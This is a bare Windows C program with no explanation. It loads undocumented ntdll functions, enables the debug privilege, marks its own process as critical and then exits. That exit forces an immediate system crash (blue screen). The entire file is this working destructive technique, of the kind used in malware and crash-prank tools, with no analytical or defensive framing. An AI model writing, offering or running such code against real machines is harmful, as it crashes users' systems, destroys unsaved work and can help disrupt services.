#include <windows.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *pfnRtlSetProcessIsCritical)(BOOLEAN, PBOOLEAN, BOOLEAN);

#define SE_DEBUG_PRIVILEGE 20

int main(void) {
    BOOLEAN bEnabled = FALSE;
    BOOLEAN bOld = FALSE;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll == NULL) return 1;

    pfnRtlAdjustPrivilege RtlAdjustPrivilege =
        (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    pfnRtlSetProcessIsCritical RtlSetProcessIsCritical =
        (pfnRtlSetProcessIsCritical)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");

    if (RtlAdjustPrivilege == NULL || RtlSetProcessIsCritical == NULL) return 1;

    RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &bEnabled);
    RtlSetProcessIsCritical(TRUE, &bOld, FALSE);

    return 0;
}